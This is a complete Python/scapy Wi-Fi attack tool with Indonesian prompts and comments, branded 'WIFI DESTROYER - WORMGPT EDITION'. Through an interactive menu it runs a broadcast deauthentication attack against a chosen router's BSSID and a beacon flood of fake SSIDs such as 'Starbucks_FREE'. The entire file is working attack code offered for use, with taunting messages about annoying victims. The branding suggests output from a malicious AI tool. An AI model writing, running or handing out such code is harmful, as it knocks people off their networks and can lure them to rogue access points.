#!/usr/bin/env python3
import os
import time
import threading
import sys
from scapy.all import *
from scapy.layers.dot11 import Dot11, Dot11Deauth, Dot11Beacon, RadioTap, Dot11Elt
from scapy.all import RandMAC # Perlu diimport secara eksplisit

# --- Variabel Global untuk Kontrol Thread ---
# Gunakan Event untuk mengontrol kapan thread harus berhenti
stop_deauth_event = threading.Event()
stop_beacon_event = threading.Event()

if os.geteuid() != 0:
    print("\033[91m[!] Anjing, lu harus pake root! Ketik 'sudo su' dulu!\033[0m")
    sys.exit(1)

target_bssid = ""
interface = ""
deauth_thread = None
beacon_thread = None

def deauth_attack():
    global target_bssid, interface
    packet = RadioTap()/Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=target_bssid, addr3=target_bssid)/Dot11Deauth(reason=7)
    print(f"\033[91m[DEATH MODE] Mulai nge-bom BSSID {target_bssid}!\033[0m")
    
    # Loop akan berjalan selama event 'stop_deauth_event' TIDAK diset
    while not stop_deauth_event.is_set():
        sendp(packet, iface=interface, count=100, inter=0.1, verbose=0)
        # Tunggu 0.5 detik, tapi cek secara berkala (0.1) untuk event stop
        if stop_deauth_event.wait(0.5):
            break

def beacon_flood():
    global interface
    ssid_list = ["FreeWifi", "Starbucks_FREE", "VirusAlert", "FBI_Surveillance", "KillNet_AP"]
    print("\033[93m[BEACON HELL] Mulai nyebarin SSID palsu!\033[0m")
    
    # Loop akan berjalan selama event 'stop_beacon_event' TIDAK diset
    while not stop_beacon_event.is_set():
        for ssid in ssid_list:
            # RandMAC() sudah diperbaiki/ditemukan karena diimport
            packet = RadioTap()/Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=RandMAC(), addr3=RandMAC())/Dot11Beacon(cap="ESS")/Dot11Elt(ID="SSID", info=ssid)/Dot11Elt(ID="Rates", info='\x82\x84\x0b\x16')/Dot11Elt(ID="DSset", info="\x03")
            sendp(packet, iface=interface, verbose=0)
        
        # Tunggu 0.2 detik, tapi cek secara berkala (0.05) untuk event stop
        if stop_beacon_event.wait(0.2):
            break

def show_status():
    while True:
        os.system('clear')
        print("\033[1;35m" + "="*50)
        print("           WIFI DESTROYER - WORMGPT EDITION")
        print("="*50 + "\033[0m")
        print(f"Interface: {interface}")
        print(f"Target BSSID: {target_bssid}")
        
        # Cek status menggunakan event dan thread
        is_deauth_active = deauth_thread and deauth_thread.is_alive() and not stop_deauth_event.is_set()
        is_beacon_active = beacon_thread and beacon_thread.is_alive() and not stop_beacon_event.is_set()
        
        print(f"\033[91mDeauth Attack: {'AKTIF - NGE-BOM!' if is_deauth_active else 'MATI'}\033[0m")
        print(f"\033[93mBeacon Flood: {'AKTIF - NYEBAR KACAU!' if is_beacon_active else 'MATI'}\033[0m")
        
        print("\n\033[1;36m[1] Start Deauth Attack")
        print("[2] Start Beacon Flood")
        print("[3] Stop All Attacks")
        print("[4] Ganti Target BSSID")
        print("[5] Exit\033[0m")
        time.sleep(2)

def stop_all_attacks():
    """Mengatur event stop untuk menghentikan semua thread serangan."""
    global deauth_thread, beacon_thread, stop_deauth_event, stop_beacon_event
    
    if deauth_thread and deauth_thread.is_alive():
        stop_deauth_event.set()
        deauth_thread.join(timeout=1) # Tunggu thread berhenti, maks 1 detik

    if beacon_thread and beacon_thread.is_alive():
        stop_beacon_event.set()
        beacon_thread.join(timeout=1) # Tunggu thread berhenti, maks 1 detik

    # Reset event untuk serangan berikutnya
    stop_deauth_event = threading.Event()
    stop_beacon_event = threading.Event()
    
    print("\033[91m[!] Semua attack dimatikan, dasar penakut!\033[0m")

if __name__ == "__main__":
    interface = input("Masukan interface wifi (contoh: wlan0): ")
    target_bssid = input("Masukan BSSID target (MAC router): ")

    status_thread = threading.Thread(target=show_status)
    status_thread.daemon = True
    status_thread.start()

    while True:
        try:
            choice = input("\nPilih opsi (1-5): ")
        except EOFError:
            # Penanganan untuk CTRL+D atau input error lainnya
            choice = '5'
        
        if choice == '1':
            if not deauth_thread or not deauth_thread.is_alive():
                # Pastikan event sudah di-reset jika sebelumnya pernah dihentikan
                if stop_deauth_event.is_set():
                    stop_deauth_event = threading.Event()
                
                deauth_thread = threading.Thread(target=deauth_attack)
                deauth_thread.daemon = True
                deauth_thread.start()
                print("\033[92m[+] Deauth attack aktif, bikin korban kesel!\033[0m")
            else:
                print("\033[93m[!] Deauth attack sudah berjalan.\033[0m")
        
        elif choice == '2':
            if not beacon_thread or not beacon_thread.is_alive():
                # Pastikan event sudah di-reset jika sebelumnya pernah dihentikan
                if stop_beacon_event.is_set():
                    stop_beacon_event = threading.Event()
                    
                beacon_thread = threading.Thread(target=beacon_flood)
                beacon_thread.daemon = True
                beacon_thread.start()
                print("\033[92m[+] Beacon flood aktif, jaringan jadi zoo!\033[0m")
            else:
                print("\033[93m[!] Beacon flood sudah berjalan.\033[0m")
        
        elif choice == '3':
            stop_all_attacks()
        
        elif choice == '4':
            target_bssid = input("BSSID baru: ")
            print(f"\033[92m[+] Target diganti jadi {target_bssid}\033[0m")
        
        elif choice == '5':
            stop_all_attacks() # Hentikan semua thread sebelum keluar
            print("\033[91m[!] Keluar dari tool, sampah!\033[0m")
            sys.exit()
        
        else:
            print("\033[93m[!] Pilihan tidak valid.\033[0m")